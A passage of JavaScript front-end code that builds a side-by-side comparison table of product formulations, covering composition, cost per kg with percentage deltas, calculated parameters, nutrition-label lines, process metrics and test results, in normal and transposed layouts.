  // quiet section labels, and a soft amber tint on rows whose values differ.
  const BS  = 'border-bottom:1px solid var(--dk-line-soft, #f1f5f9)';
  const hStyle = _fCompareHeaderH ? `height:${_fCompareHeaderH}px;` : '';
  const thF = f => {
    const key = `__form_${f.id}`;
    // Default width so table-layout:fixed has an explicit width to honor
    // (without it, an unresized column would fall back to auto sizing).
    // min-width:48 lets the user drag a column genuinely narrow. The name wraps (Jun, 14 Dec: "display formula names
    // fully by wrapping"), up to 3 lines, then an ellipsis with the full name in the title tooltip.
    const w = _fCompareColWidths[key] || 140;
    return `<th data-compare-col="${key}" style="padding:8px 10px;background:var(--dk-subtle, #f8fafc);font-size:12px;text-align:left;vertical-align:top;width:${w}px;min-width:48px;${hStyle}position:relative" title="${esc(f.name)}">
      <a class="fc-head-link" style="display:-webkit-box;-webkit-box-orient:vertical;-webkit-line-clamp:3;overflow:hidden;white-space:normal;overflow-wrap:anywhere;line-height:1.3;cursor:pointer;font-weight:700" onclick="navigate('formulation-detail',${fdParams(f.id,'composition')})">${esc(f.name)}</a>
      ${f.version?`<div style="font-size:10.5px;color:var(--dk-muted, #64748b);font-weight:400;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">v${esc(f.version)}</div>`:''}
    </th>`;
  };
  const fieldSortActive = _fCompareSortCol === 'Field';
  const fieldArrow = fieldSortActive ? sortIndicatorHtml(_fCompareSortDir === 'asc' ? 'asc' : 'desc') : '';
  const fieldW = _fCompareColWidths['Field'] || 200;
  const fieldWStyle = `width:${fieldW}px;min-width:48px;`;
  const th0 = txt => `<th data-compare-col="Field" style="padding:8px 10px;background:var(--dk-subtle, #f8fafc);font-size:11px;vertical-align:top;color:var(--text-muted);text-transform:uppercase;letter-spacing:.5px;text-align:left;white-space:nowrap;cursor:pointer;user-select:none;${fieldWStyle}${hStyle}position:relative" onclick="compareSort('Field')">${txt}${fieldArrow}</th>`;
  const rl  = txt => `<td style="padding:6px 10px;${BS};font-size:12.5px;font-weight:600;color:var(--dk-text, #0f172a);white-space:nowrap;overflow:hidden;text-overflow:ellipsis" title="${esc(String(txt).replace(/<[^>]*>/g,''))}">${txt}</td>`;
  // Zebra restarts in each section; sec() runs before its rows (left-to-right).
  let band = 0;
  const sec = (label, cols) => { band = 0; return `<tr class="fc-sec"><td colspan="${cols}"><span>${label}</span></td></tr>`; };
  const cols = forms.length + 1;

  // Helper: are all raw text values the same across a row?
  const isDiff = (vals) => new Set(vals.map(v => v.replace(/<[^>]*>/g,'').trim())).size > 1;

  // ---- General rows ----
  // Cost / kg in the viewer's display currency (the "Cost in …" toolbar control
  // feeds getDisplayCurrency() and re-renders, so this row tracks the selector).
  // Computed once per formula here; reused for the row's display + raw values.
  const _cmpCosts = forms.map(f => {
    try { const c = (typeof computeFormulationCost === 'function') ? computeFormulationCost(f) : null; return (c && isFinite(c.perKg) && !c.nonePriced) ? c : null; }   // nothing priced is "—", not $0.00
    catch (_) { return null; }
  });
  // …else the one the others were started from: a copy is newer, so it came first and the original read "+25%" (24 Dec).
  const _cmpOrigin = f => _cmpCosts[forms.indexOf(f)] && !forms.some(g => g.id === f.startedFromId) && forms.some(g => g.startedFromId === f.id);
  let _cmpBase = forms.findIndex((f, i) => /^approved$/i.test(String(f.status || '')) && _cmpCosts[i]);
  if (_cmpBase < 0) _cmpBase = Math.max(0, forms.findIndex(_cmpOrigin));
  const _fmtCost = c => (typeof formatMoney === 'function') ? formatMoney(c.perKg, c.currency || 'USD') : (c.perKg.toFixed(2) + ' ' + (c.currency || ''));
  const generalDefs = [
    { label: 'ID',          vals: forms.map(f => `<code style="font-size:11px;color:var(--text-muted);white-space:nowrap">${esc(f.uid||'')}</code>`), raw: forms.map(f => f.uid||'') },
    { label: 'Status',      vals: forms.map(f => statusBadge(f.status)),                            raw: forms.map(f => f.status||'') },
    { label: 'Type',        vals: forms.map(f => f.type?`<span class="badge badge-purple fl-val">${esc(f.type)}</span>`:'—'), raw: forms.map(f=>f.type||'') },
    { label: 'Project',     vals: forms.map(f => { const p=db.projects.find(p=>p.id===f.projectId); return p?esc(p.name):'—'; }), raw: forms.map(f=>db.projects.find(p=>p.id===f.projectId)?.name||'') },
    { label: 'Ingredients', vals: forms.map(f => `<strong>${(f.composition||[]).length}</strong>`), raw: forms.map(f=>String((f.composition||[]).length)) },
    { label: 'Steps',       vals: forms.map(f => String((f.steps||[]).length)),                     raw: forms.map(f=>String((f.steps||[]).length)) },
    { label: 'Samples',     vals: forms.map(f => String(_compareSampleCount(f.id))), raw: forms.map(f => String(_compareSampleCount(f.id))) },
    { label: 'Batches',     vals: forms.map(f => String(_compareBatchCount(f.id))),  raw: forms.map(f => String(_compareBatchCount(f.id))) },
    // Each later formula's cost against the first (DF-1214c #5: a cost-down read $0.80 against $1.03 and left the sum to you).
    // Against the approved formula when one is in the comparison (DF-1215b M4: the newest cost-down came first, so the
    // original read "+20%"), else the first.
    { label: 'Cost / kg',   vals: _cmpCosts.map((c, i) => c ? _fmtCost(c) + _fcCostDelta(_cmpCosts[_cmpBase], c, i === _cmpBase ? 0 : 1, forms[_cmpBase]) : '—'), raw: _cmpCosts.map(c => c ? String(c.perKg) : '') },
    ..._fcRxRows(forms),
  ].filter(d => !(d.label === 'Cost / kg' && (typeof flCostHidden === 'function' && flCostHidden())));   // 0267

  const showGeneral     = _fCompareSections.has('general');
  const showProcess     = _fCompareSections.has('process');
  const showComposition = _fCompareSections.has('composition');
  const showCustom      = _fCompareSections.has('custom');
  const showTests       = _fCompareSections.has('tests');
  const showParams      = _fCompareSections.has('params');
  const _theo           = showParams ? _faTheoTable(forms) : { names: [], cell: () => ({ d: '—', r: '' }) };
  const showLabel       = _fCompareSections.has('label');
  const _lab            = showLabel ? _faLabelTable(forms) : { names: [], cell: () => ({ d: '—', r: '' }) };

  // ---- Test-result rows (latest reading per parameter, rolled up per formula) ----
  const _tt = showTests ? _faTestTable(forms) : null;
  const testMaps  = showTests ? forms.map(f => _tt.mapOf(f)) : [];
  const testNames = showTests ? _tt.names : [];

  // ---- Process metric rows (derived from f.steps[]) ----
  const _cmpProc = forms.map(_fProcessMetrics);
  const processDefs = _FPROC_COLS.map(col => ({
    label: col,
    vals: _cmpProc.map(m => _fProcCell(col, m).d),
    raw:  _cmpProc.map(m => _fProcCell(col, m).r),
  }));

  // Apply field-name sort when active
  const fieldSortDir = _fCompareSortCol === 'Field' ? _fCompareSortDir : null;
  // key: 'label' for {label} objects, 'name' for {name} objects, 'str' for plain strings
  const sortByLabel = (arr, key = 'label') => {
    if (!fieldSortDir) return arr;
    return arr.slice().sort((a, b) => {
      const la = key === 'str' ? String(a) : key === 'name' ? String(a.name||'') : String(a.label||'');
      const lb = key === 'str' ? String(b) : key === 'name' ? String(b.name||'') : String(b.label||'');
      const cmp = la.localeCompare(lb, undefined, { sensitivity: 'base' });
      return fieldSortDir === 'asc' ? cmp : -cmp;
    });
  };

  // Row tint = Compare Results' rule (numbers >5% apart, text case-insensitive);
  // ID always differs, so it never tints. With Diff Only on, every row differs.
  const differs = (raw) => (typeof _tcKeysDiffer === 'function') ? _tcKeysDiffer(raw) : isDiff(raw);
  const renderRow = (label, vals, rawVals) => {
    if (_fCompareDiffOnly && !isDiff(rawVals)) return '';
    const tint = !_fCompareDiffOnly && label !== 'ID' && differs(rawVals);
    const cells = vals.map(v => `<td style="padding:6px 10px;${BS};font-size:12.5px">${v}</td>`).join('');
    const cls = 'fc-row' + (band++ % 2 ? ' fc-band' : '') + (tint ? ' fc-diff' : '');
    return `<tr class="${cls}">${rl(label)}${cells}</tr>`;
  };

  const ingSearchLower = _fCompareIngSearch.toLowerCase();

  return _fcSameNote(_fcMuteDiff(`<table style="border-collapse:collapse;width:100%;table-layout:fixed" id="compare-tbl">
    <thead><tr>
      ${th0('Field')}
      ${forms.map(f => thF(f)).join('')}
    </tr></thead>
    <tbody>
      ${showGeneral ? sec(flMsg('ui.fma.sec_general', null, "General"), cols) + sortByLabel(generalDefs.filter(r => !_fCompareHiddenCols.has(r.label))).map(r => renderRow(r.label, r.vals, r.raw)).join('') : ''}
      ${showComposition && allIngs.length ? sec(flMsg('ui.rpt.sec_composition', null, "Composition") + _faNoPctNote(forms), cols) + sortByLabel(allIngs
        .filter(ing => !_fCompareHiddenCols.has(ing.name) && (!ingSearchLower || ing.name.toLowerCase().includes(ingSearchLower))), 'name')
        .map(ing => {
          // Value source depends on _fAnalysisIngValueMode. 'pct' uses
          // _asmIngredientMap (effective wt-% with sub-formula
          // flattening — leaf ingredients in nested formulas surface
          // here). 'abs' (default) reads c.amount + c.unit verbatim
          // from top-level rows, preserving the unit the user typed.
          const pctMode = _fAnalysisIngValueMode === 'pct';
          const rawVals = forms.map(f => {
            if (pctMode && !_faNoPct(f)) {
              const v = _faEffectiveIngPctMap(f).get(ing.id);
              // Absent = 0: a row only one formula has is a difference, and tints (DF-1214c #5: a swapped ingredient didn't).
              return (v !== undefined && v !== null) ? String(v) : '0';
            }
            const c=(f.composition||[]).find(c=>c.ingredientId===ing.id);
            return c?String(c.amount):'0';
          });
          const dispVals = forms.map((f) => {
            if (pctMode && !_faNoPct(f)) {
              const v = _faEffectiveIngPctMap(f).get(ing.id);
              if (v === undefined || v === null) return '<span style="color:var(--dk-dim, #d1d5db)">—</span>';
              const rounded = (typeof v === 'number') ? +v.toFixed(2) : v;
              return `<span style="font-weight:600;color:var(--text)">${rounded}</span> <span style="font-size:11px;color:var(--dk-faint, #94a3b8)">wt%</span>`;
            }
            const c=(f.composition||[]).find(c=>c.ingredientId===ing.id);
            return c ? `<span style="font-weight:600;color:var(--text)">${esc(c.amount)}</span> <span style="font-size:11px;color:var(--dk-faint, #94a3b8)">${esc(c.unit ||'wt%')}</span>` : '<span style="color:var(--dk-dim, #d1d5db)">—</span>';
          });
          return renderRow(esc(ing.name), dispVals, rawVals);
        }).join('') : ''}
      ${showCustom && allCfNames.length ? sec(flMsg('ui.proj.custom_fields', null, "Custom Fields"), cols) + sortByLabel(allCfNames.filter(n => !_fCompareHiddenCols.has(n)), 'str').map(name => {
          const vals = forms.map(f => { const cf=(f.customFields||[]).find(c=>c.name===name); return cf?esc(cf.value):'—'; });
          // The row label goes in as HTML: a custom field's name is typed by a member, so it is escaped here (QA, 17 Nov:
          // it went in raw and a name with markup ran on every member's Compare).
          return renderRow(esc(name), vals, vals);
        }).join('') : ''}
      ${showParams && _theo.names.length ? sec(flMsg('ui.bat.params_tab', null, "Params"), cols) + sortByLabel(_theo.names.filter(n => !_fCompareHiddenCols.has(n)), 'str').map(name => {
          const cs = forms.map(f => _theo.cell(f, name));
          return renderRow(esc(name), cs.map(c => c.d), cs.map(c => c.r));
        }).join('') : ''}
      ${showLabel && _lab.names.length ? sec(flMsg('ui.nl.tab.label', null, "Label") + ' <span style="font-weight:400;text-transform:none;letter-spacing:0">' + flMsg('ui.fma.per_serving_decl', null, "per serving, as declared") + '</span>', cols) + _lab.names.filter(n => !_fCompareHiddenCols.has(n)).map(name => {
          const cs = forms.map(f => _lab.cell(f, name));
          return renderRow(esc(name), cs.map(c => c.d), cs.map(c => c.r));
        }).join('') : ''}
      ${showProcess ? sec(flMsg('ui.col.process', null, "Process"), cols) + sortByLabel(processDefs.filter(r => !_fCompareHiddenCols.has(r.label))).map(r => renderRow(r.label, r.vals, r.raw)).join('') : ''}
      ${showTests ? sec(flMsg('ui.fma.sec_tests', null, "Test Results"), cols) + (() => {
          const names = testNames.filter(n => !_fCompareHiddenCols.has(n));
          if (!names.length) return `<tr><td colspan="${cols}" style="padding:8px 10px;${BS};color:var(--dk-faint, #94a3b8);font-size:12px">${flMsg('ui.fma.no_test_results', null, "No test results recorded for these formulas yet — log tests, then their latest readings show here.")}</td></tr>`;
          return sortByLabel(names, 'str').map(name => {
            const vals = testMaps.map(pm => _faTestCellHtml(pm, name));
            const raw  = testMaps.map(pm => _faTestCellRaw(pm, name));
            return renderRow(esc(name), vals, raw);
          }).join('');
        })() : ''}
    </tbody>
  </table>`), cols);
}

// Compare Results' mute rule: when more than 60% of the rows differ (3+ rows),
// tinting them all says nothing, so drop the tint.
// Diff only: a section whose rows were all the same kept its heading over nothing (DF-1214b #9: two identical
// recipes showed empty Composition and Process). Say so under the heading instead.
function _fcSameNote(html, cols) {
  if (!_fCompareDiffOnly) return html;
  const note = `<tr class="fc-same"><td colspan="${cols}" style="padding:6px 10px;color:var(--dk-faint, #94a3b8);font-size:12px">Same in every formula</td></tr>`;
  return html.replace(/(<tr class="fc-sec">(?:(?!<\/tr>)[\s\S])*<\/tr>)(\s*)(?=<tr class="fc-sec"|<\/tbody>)/g, (m, head, ws) => head + note + ws);
}
// The reacting pair of each formula (a soap's superfat, a 2K's index), when any of them has one.
function _fcRxRows(forms) {
  if (typeof flRxBalance !== 'function') return [];
  const bal = forms.map(f => { try { const b = flRxBalance(f.composition || []); return Array.isArray(b) ? b : []; } catch (_) { return []; } });
  const name = x => (x.superfat != null ? 'Superfat' : x.label);
  return [...new Set(bal.flatMap(b => b.filter(x => x.index != null).map(name)))].map(label => {
    const at = bal.map(b => b.find(x => x.index != null && name(x) === label));
    const txt = x => (x.superfat != null ? `${+x.superfat.toFixed(1)}%` : `${+x.index.toFixed(1)}${/%$/.test(label) ? '%' : ''}`);
    return { label, vals: at.map(x => !x ? '—' : x.lyeExcess ? `<strong style="color:var(--dk-red-fg, #dc2626)">${esc(txt(x))} (lye excess)</strong>` : esc(txt(x))), raw: at.map(x => x ? txt(x) : '') };
  });
}
function _fcCostDelta(base, c, i, baseF) {
  if (!i || !base || !c || !(base.perKg > 0) || !Number.isFinite(c.perKg) || (base.currency || 'USD') !== (c.currency || 'USD')) return '';
  const pct = (c.perKg - base.perKg) / base.perKg * 100;
  if (Math.abs(pct) < 0.5) return '';
  const col = pct < 0 ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.ui.var.a82fda0128", { defaultValue: "var(--dk-green-fg, #15803d)" }) : ('var(--dk-green-fg, #15803d)')) : (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.views.formulations-analyze.ui.var.f56ff27f29", { defaultValue: "var(--dk-amber-fg, #b45309)" }) : ('var(--dk-amber-fg, #b45309)'));
  return ` <span class="fc-cost-delta" style="font-size:11px;font-weight:600;color:${col}" data-tip="${('Against ' + (baseF && baseF.name ? baseF.name : 'the first formula')).replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;')}">${pct > 0 ? '+' : '−'}${Math.abs(pct).toFixed(0)}%</span>`;
}
function _fcMuteDiff(html) {
  const rows = (html.match(/class="fc-row/g) || []).length;
  const diffs = (html.match(/ fc-diff"/g) || []).length;
  return (rows >= 3 && diffs / rows > 0.6) ? html.replace(/ fc-diff"/g, '"') : html;
}

// Calculated parameters (the Params tab) for the comparison (62o; Jun, 17 Nov: the printed comparison had them, the
// screen did not). One entry per parameter name with its unit, in first-seen order; each formula's value is worked
// out by the Params engine on its own composition, so it is the number its Params tab shows.
//   → { names: ['Energy (kcal/100g)', …], cell(f, name) → { d: html, r: plain text for diff, sort and CSV } }
function _faTheoTable(forms) {
  const names = [], seen = new Map(), per = new Map();
  const none = { d: '<span style="color:var(--dk-dim, #d1d5db)">—</span>', r: '' };
  if (typeof _tpEffectiveParams !== 'function' || typeof _tpEvaluateAll !== 'function' || typeof _tpBuildRows !== 'function') return { names, cell: () => none };
  // A parameter on some formulas only is worked out on the others too, from the first formula's definition (DF-1215b
  // M5: PVC added to the cost-downs read "—" on the original it was being compared against). A borrowed definition
  // that reads another [Parameter] the formula lacks gives no value, not an error; a text claim is not lent.
  const defs = new Map(), labelOf = p => String(p.name).trim() + (p.unit ? ` (${p.unit})` : '');
  forms.forEach(f => { try { _tpEffectiveParams('formulation', f).forEach(p => { if (p && String(p.name || '').trim()) { const k = labelOf(p).toLowerCase(); if (!defs.has(k)) defs.set(k, { p, from: f }); } }); } catch (_) {} });
  forms.forEach(f => {
    const m = new Map();
    try {
      const own = _tpEffectiveParams('formulation', f).filter(p => p && String(p.name || '').trim());
      const ownKeys = new Set(own.map(p => labelOf(p).toLowerCase()));
      const lent = [...defs.entries()].filter(([k]) => !ownKeys.has(k)).map(([, d]) => ({ ...d.p, id: '_lent_' + d.p.id, _from: d.from }));
      const params = [...own, ...lent];
      const comp = (typeof _tpEffectiveComposition === 'function') ? (_tpEffectiveComposition('formulation', f).rows || []) : (f.composition || []);
      const res = _tpEvaluateAll(params, _tpBuildRows(comp));
      [...defs.keys()].forEach(k => { const d = defs.get(k); if (!seen.has(k)) { seen.set(k, labelOf(d.p)); names.push(labelOf(d.p)); } });
      params.forEach(p => {
        const k = labelOf(p).toLowerCase();
        if (m.has(seen.get(k))) return;
        const r = res[p.id] || {};
        m.set(seen.get(k), { ...(p._from ? (r.error || !Number.isFinite(r.value) ? {} : { ...r, lentFrom: p._from }) : r), unit: p.unit || '' });
      });
    } catch (_) {}
    per.set(f.id, m);
  });
  const fmt = (typeof _tpFmtValue === 'function') ? _tpFmtValue : (v => String(+v.toPrecision(4)));
  const cell = (f, name) => {
    const r = (per.get(f.id) || new Map()).get(name);
    if (!r) return none;
    if (r.error) return { d: `<span style="color:var(--dk-red-fg, #b91c1c)" data-tip="${esc(String(r.error))}">ERR</span>`, r: 'ERR' };
    if (r.needsDensity) return { d: `<span style="color:var(--dk-amber-fg, #b45309)" data-tip="${esc((typeof flNeedsLead === 'function' ? flNeedsLead(r.needsDensity) : 'Needs a density') + ': ' + r.needsDensity.join(', '))}">—</span>`, r: '' };
    if (typeof r.value === 'string' && r.value) return { d: esc(r.value), r: r.value };
    if (!Number.isFinite(r.value)) return none;
    if (r.lentFrom) return { d: `<span style="font-weight:600;color:var(--text)" data-tip="${esc(`Not on this formula's Params tab. Worked out with ${r.lentFrom.name || 'another formula'}'s definition.`)}">${esc(String(fmt(r.value, r.unit)))}*</span>`, r: String(+r.value.toPrecision(6)) };
    return { d: `<span style="font-weight:600;color:var(--text)">${esc(String(fmt(r.value, r.unit)))}</span>`, r: String(+r.value.toPrecision(6)) };
  };
  return { names, cell };
}

// The nutrition label (the formula's Label tab, Pro) for the comparison (62p): the serving, then the fifteen label
// lines per serving as declared (FDA-rounded) with their % Daily Value. A nutrient no ingredient has filled reads
// "no data", not 0. No rows on Free, or when none of the picked formulas has food data.
//   → { names, cell(f, name) → { d: html, r: plain text } }
function _faLabelOn() { return typeof flNlCompute === 'function' && (typeof hasFeature !== 'function' || hasFeature('formulations.nutritionLabel')); }
function _faLabelTable(forms) {
  const none = { d: '<span style="color:var(--dk-dim, #d1d5db)">—</span>', r: '' };
  const out = { names: [], cell: () => none };
  if (!_faLabelOn() || typeof flNlHasFoodData !== 'function') return out;
  const per = new Map();
  forms.forEach(f => {
    try {
      if (!flNlHasFoodData(f)) return;
      const c = flNlCompute(f);
      if (c.ok) per.set(f.id, { c, sv: flNlServing(f), st: _nlSettings(f), lines: flNlLines(f, c) });
    } catch (_) {}
  });
  if (!per.size) return out;
  const keyOf = new Map([['Serving size', null]]);
  FL_NL_NUTRIENTS.forEach(n => keyOf.set(`${n.label} per serving${n.key === 'energy' ? '' : ` (${n.unit})`}`, n.key));
  // Project 20: what a serving and a container cost to make, and the margin when a sell price is set.
  const costs = new Map();
  if (typeof flNlCost === 'function') per.forEach((_, id) => { try { const k = flNlCost(forms.find(f => f.id === id)); if (k.ok) costs.set(id, k); } catch (_) {} });
  const COST_ROWS = { 'Cost per serving': k => [k.perServingFull, k.currency], 'Cost per container': k => [k.perContainer, k.currency], 'Margin per serving (%)': k => [k.price ? k.price.marginPct : null, '%'] };
  if (costs.size) Object.keys(COST_ROWS).forEach(n => { if (n !== 'Margin per serving (%)' || [...costs.values()].some(k => k.price)) keyOf.set(n, '$' + n); });
  const muted = 'font-size:11px;color:var(--dk-faint, #94a3b8)';
  const cell = (f, name) => {
    const p = per.get(f.id);
    if (!p || !keyOf.has(name)) return none;
    const key = keyOf.get(name);
    if (typeof key === 'string' && key[0] === '$') {
      const k = costs.get(f.id), pair = k ? COST_ROWS[name](k) : null;
      if (!pair || !Number.isFinite(pair[0])) return none;
      if (pair[1] === '%') return { d: `<span style="font-weight:600;color:var(${pair[0] >= 0 ? '--text' : '--danger'})">${esc(String(+pair[0].toFixed(1)))}%</span>`, r: String(+pair[0].toFixed(1)) };
      return { d: `<span style="font-weight:600;color:var(--text)">${esc(_nlMoney(pair[0], pair[1]))}</span>`, r: String(+pair[0].toPrecision(4)) };
    }
    if (key === null) {
      const t = `${p.sv.amount} ${p.sv.unit}${p.st.household ? ` (${p.st.household})` : ''}`;
      return { d: esc(t) + (p.st.serving == null ? ` <span style="${muted}" data-tip="No serving set on the Label tab">default</span>` : ''), r: t };
    }
    if ((p.c.missing[key] || []).length >= p.c.withData) return { d: `<span style="${muted}" data-tip="No ingredient has this filled">no data</span>`, r: '' };
    const l = p.lines.find(x => x.key === key);
    if (!l) return none;
    return { d: `<span style="font-weight:600;color:var(--text)">${esc(l.text)}</span>${l.pct == null ? '' : ` <span style="${muted}">${l.pct}% DV</span>`}`, r: l.lt ? l.text : String(l.declared) };
  };
  return { names: [...keyOf.keys()], cell };
}

function _compareTableTransposed(forms) {
  // See _compareTableNormal — same expansion rule for pct mode.
  const allIngIds  = _faCompareIngIds(forms);
  const allIngs    = _faIngBySize(forms, allIngIds.map(id => db.ingredients.find(i => i.id === id)).filter(Boolean));
  const allCfNames = [...new Set(forms.flatMap(f => (f.customFields||[]).map(cf => cf.name)))];
  const BS = 'border-bottom:1px solid var(--dk-line-soft, #f1f5f9)';   // Compare Results' look (see _compareTableNormal)
  const ingSearchLower = _fCompareIngSearch.toLowerCase();

  const showGeneral     = _fCompareSections.has('general');
  const showProcess     = _fCompareSections.has('process');
  const showComposition = _fCompareSections.has('composition');
  const showCustom      = _fCompareSections.has('custom');
  const showTests       = _fCompareSections.has('tests');
  const showParams      = _fCompareSections.has('params');
  const _theo           = showParams ? _faTheoTable(forms) : { names: [], cell: () => ({ d: '—', r: '' }) };
  const showLabel       = _fCompareSections.has('label');
  const _lab            = showLabel ? _faLabelTable(forms) : { names: [], cell: () => ({ d: '—', r: '' }) };

  // Test-result columns: parameter names, resolved via a per-formula summary
  // cache. If a parameter name collides with an ingredient/custom/process col
  // (rare), the earlier section keeps the column — see the de-dupe below.
  const _tt         = showTests ? _faTestTable(forms) : null;
  const testNames   = showTests ? _tt.names : [];
  const testSet     = new Set(testNames);
  const _testMapOf  = f => _tt ? _tt.mapOf(f) : new Map();

  const _theoSet = new Set(_theo.names), _labSet = new Set(_lab.names);
  // Build column headers (fields), respecting hidden cols and search filter
  let cols = [];
  if (showGeneral)     cols.push(...['ID','Status','Type','Project','Ingredients','Steps','Samples','Batches',...((typeof flCostHidden === 'function' && flCostHidden()) ? [] : ['Cost / kg'])].filter(c => !_fCompareHiddenCols.has(c)));
  if (showComposition) cols.push(...allIngs.filter(i => !_fCompareHiddenCols.has(i.name) && (!ingSearchLower || i.name.toLowerCase().includes(ingSearchLower))).map(i=>i.name));
  if (showCustom)      cols.push(...allCfNames.filter(c => !_fCompareHiddenCols.has(c)));
  if (showParams)      cols.push(..._theo.names.filter(c => !_fCompareHiddenCols.has(c)));
  if (showLabel)       cols.push(..._lab.names.filter(c => !_fCompareHiddenCols.has(c)));
  if (showProcess)     cols.push(..._FPROC_COLS.filter(c => !_fCompareHiddenCols.has(c)));
  if (showTests)       cols.push(...testNames.filter(c => !_fCompareHiddenCols.has(c)));
  // Drop any duplicate column names (a test parameter equal to an ingredient
  // name would otherwise render two identical headers); first occurrence wins.
  cols = [...new Set(cols)];
  // Apply custom column order (drag-to-reorder), keeping only cols that are still visible
  if (_fCompareColOrder.length) {
    cols = [..._fCompareColOrder.filter(c => cols.includes(c)), ...cols.filter(c => !_fCompareColOrder.includes(c))];
  }

  // Memoized cost-per-kg in the display currency (see normal mode). Reused by
  // getCellVal + getRawVal so computeFormulationCost runs once per formula.
  const _costCache = new Map();
  const _costOf = f => {
    if (_costCache.has(f.id)) return _costCache.get(f.id);
    let c = null;
    try { const r = (typeof computeFormulationCost === 'function') ? computeFormulationCost(f) : null; c = (r && isFinite(r.perKg) && !r.nonePriced) ? r : null; } catch (_) {}
    _costCache.set(f.id, c); return c;
  };
  const getCellVal = (f, col) => {
    if (col==='ID')          return `<code style="font-size:11px;color:var(--text-muted);white-space:nowrap">${esc(f.uid||'')}</code>`;
    if (col==='Status')      return statusBadge(f.status);
    if (col==='Type')        return f.type?`<span class="badge badge-purple fl-val">${esc(f.type)}</span>`:'—';
    if (col==='Project')     { const p=db.projects.find(p=>p.id===f.projectId); return p?esc(p.name):'—'; }
    if (col==='Ingredients') return `<strong>${(f.composition||[]).length}</strong>`;
    if (col==='Cost / kg')   { const c=_costOf(f); return c ? ((typeof formatMoney==='function')?formatMoney(c.perKg, c.currency||'USD'):(c.perKg.toFixed(2)+' '+(c.currency||''))) : '—'; }
    if (col==='Steps')       return String((f.steps||[]).length);
    if (col==='Samples')     return String(_compareSampleCount(f.id));
    if (col==='Batches')     return String(_compareBatchCount(f.id));
    if (_FPROC_COLS.includes(col)) return _fProcCell(col, _fProcessMetrics(f)).d;
    const cf = (f.customFields||[]).find(c=>c.name===col);
    if (cf) return esc(cf.value);
    const ing = allIngs.find(i=>i.name===col);
    if (ing) {
      if (_faPctFor(f)) {
        const v = _faEffectiveIngPctMap(f).get(ing.id);
        if (v === undefined || v === null) return '<span style="color:var(--dk-dim, #d1d5db)">—</span>';
        const rounded = (typeof v === 'number') ? +v.toFixed(2) : v;
        return `<span style="font-weight:600;color:var(--text)">${rounded}</span> <span style="font-size:11px;color:var(--dk-faint, #94a3b8)">wt%</span>`;
      }
      const c=(f.composition||[]).find(c=>c.ingredientId===ing.id);
      return c?`<span style="font-weight:600;color:var(--text)">${esc(c.amount)}</span> <span style="font-size:11px;color:var(--dk-faint, #94a3b8)">${esc(c.unit ||'wt%')}</span>`:'<span style="color:var(--dk-dim, #d1d5db)">—</span>';
    }
    if (_theoSet.has(col)) return _theo.cell(f, col).d;
    if (_labSet.has(col)) return _lab.cell(f, col).d;
    if (testSet.has(col)) return _faTestCellHtml(_testMapOf(f), col);
    return '—';
  };
  const getRawVal = (f, col) => {
    if (col==='ID')          return f.uid||'';
    if (col==='Status')      return f.status||'';
    if (col==='Type')        return f.type||'';
    if (col==='Project')     return db.projects.find(p=>p.id===f.projectId)?.name||'';
    if (col==='Ingredients') return String((f.composition||[]).length);
    if (col==='Cost / kg')   { try { const _c=(typeof computeFormulationCost==='function')?computeFormulationCost(f):null; return (_c&&isFinite(_c.perKg)&&!_c.nonePriced)?String(_c.perKg):''; } catch(_){ return ''; } }
    if (col==='Steps')       return String((f.steps||[]).length);
    if (col==='Samples')     return String(_compareSampleCount(f.id));
    if (col==='Batches')     return String(_compareBatchCount(f.id));
    if (_FPROC_COLS.includes(col)) return _fProcCell(col, _fProcessMetrics(f)).r;
    const cf = (f.customFields||[]).find(c=>c.name===col);
    if (cf) return cf.value||'';
    const ing = allIngs.find(i=>i.name===col);
    if (ing) {
      if (_faPctFor(f)) {
        const v = _faEffectiveIngPctMap(f).get(ing.id);
        return (v !== undefined && v !== null) ? String(v) : '';
      }
      const c=(f.composition||[]).find(c=>c.ingredientId===ing.id);
      return c?String(c.amount):'';
    }
    if (_theoSet.has(col)) return _theo.cell(f, col).r;
    if (_labSet.has(col)) return _lab.cell(f, col).r;
    if (testSet.has(col)) return _faTestCellRaw(_testMapOf(f), col);
    return '';
  };

  // Sort forms
  let sortedForms = forms.slice();
  if (_fCompareSortCol) {
    sortedForms.sort((a, b) => {
      const va = _fCompareSortCol === 'Formula' ? a.name : getRawVal(a, _fCompareSortCol);
      const vb = _fCompareSortCol === 'Formula' ? b.name : getRawVal(b, _fCompareSortCol);
      const na = parseFloat(va), nb = parseFloat(vb);
      const cmp = (!isNaN(na) && !isNaN(nb)) ? na - nb : va.localeCompare(vb, undefined, { numeric: true, sensitivity: 'base' });
      return _fCompareSortDir === 'asc' ? cmp : -cmp;
    });
  }

  const thStyle    = `padding:8px 10px;background:var(--dk-subtle, #f8fafc);font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:.5px;white-space:nowrap;text-align:left;position:relative`;
  const hStyle = _fCompareHeaderH ? `height:${_fCompareHeaderH}px;` : '';
  const thSortable = (col) => {
    const active = _fCompareSortCol === col;
    const arrow = active ? sortIndicatorHtml(_fCompareSortDir === 'asc' ? 'asc' : 'desc') : '';
    const w = _fCompareColWidths[col];
    const wStyle = w ? `width:${w}px;min-width:${w}px;` : '';
    return `<th data-compare-col="${esc(col)}" style="${thStyle};${wStyle}${hStyle}cursor:pointer;user-select:none" onclick="compareSort('${escJsAttr(col)}')">
      ${esc(col)}${arrow}
    </th>`;
  };

  // Tint a parameter COLUMN whose values differ across the formulas (the
  // transposed twin of the row tint), muted when most columns differ.
  const colDiff = cols.map(c => c !== 'ID' && !_fCompareDiffOnly && ((typeof _tcKeysDiffer === 'function')
    ? _tcKeysDiffer(sortedForms.map(f => getRawVal(f, c)))
    : new Set(sortedForms.map(f => getRawVal(f, c))).size > 1));
  const nDiff = colDiff.filter(Boolean).length;
  if (cols.length >= 3 && nDiff / cols.length > 0.6) colDiff.fill(false);
  return `<table style="border-collapse:collapse;width:100%" id="compare-tbl">
    <thead><tr>
      ${thSortable('Formula')}
      ${cols.map(c => thSortable(c)).join('')}
    </tr></thead>
    <tbody>
      ${sortedForms.map((f, fi) => {
        const raws = cols.map(c => getRawVal(f,c));
        if (_fCompareDiffOnly) {
          // In transposed mode, diff-only means: hide formula row if all values match the first (sorted) formula
